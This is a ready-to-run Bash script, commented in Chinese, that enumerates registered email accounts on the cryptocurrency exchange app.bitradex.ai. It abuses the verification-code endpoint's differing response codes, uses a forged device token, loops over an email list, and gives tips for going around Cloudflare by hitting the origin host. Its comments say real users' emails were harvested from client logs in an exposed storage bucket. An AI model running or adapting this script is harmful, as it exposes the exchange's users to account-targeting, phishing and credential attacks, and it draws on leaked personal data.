#!/usr/bin/env bash
# Bitradex app.bitradex.ai 发码接口邮箱账号存在性枚举
# 判据：code=303 用户不存在 / code=104 已注册（进入图形验证码分支）
# 注意：打源站 app.bitradex.ai，不要打 www（Cloudflare 对 doSendCode 路径返回 444 + retry-after）

BASE="${BASE:-https://app.bitradex.ai}"
CODETYPE="${CODETYPE:-102}"          # 也可用 USER_2001
INTERVAL="${INTERVAL:-1}"            # 秒，批量务必限速
TOKEN="2f1a9c0b7d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f90"  # 任意 32 位 hex，软校验

send_code() {
  local email="$1"
  curl -s --max-time 15 -X POST "$BASE/v1/user/msg/doSendCode?codeType=$CODETYPE" \
    -H "Host: $(echo "$BASE" | sed 's#https\?://##')" \
    -H 'Content-Type: application/json' \
    -H 'device: web' -H 'tenant-id: 1' -H 'lang: cn' \
    -H "device-token: $TOKEN" \
    -d "{\"codeType\":\"$CODETYPE\",\"receiveAddress\":\"$email\",\"msgType\":2,\"regChannel\":\"ub\"}"
}

# 单发示例
# send_code 'nobody_$(date +%s)@example.org'
# send_code 'known_user@example.com'

# 批量：每行一个邮箱
while read -r email; do
  [ -z "$email" ] && continue
  resp="$(send_code "$email")"
  case "$resp" in
    *'"code":303'*) echo "NOT_EXISTS  $email" ;;
    *'"code":104'*) echo "EXISTS      $email" ;;
    *'"code":504'*) echo "NO_DEVID    $email  (缺 device-token?  $resp)" ;;
    *)              echo "UNKNOWN     $email  $resp" ;;
  esac
  sleep "$INTERVAL"
done < "${1:-emails.txt}"

# 阴性基线自检（每次批量前后各跑一次，确认 oracle 未失效）
#   random 邮箱 -> 必须 303
#   已知客观存在的账号 -> 必须 104
#
# 阳性对照邮箱来源（本次实测）：bitradex-prod-public 桶 app/user/rpt/*.zip 客户端日志中
# getUserInfo 回显 emailAuth=1 的真实注册用户。复用时优先找同类日志/注册回显自证，
# 不要凭猜测当对照。
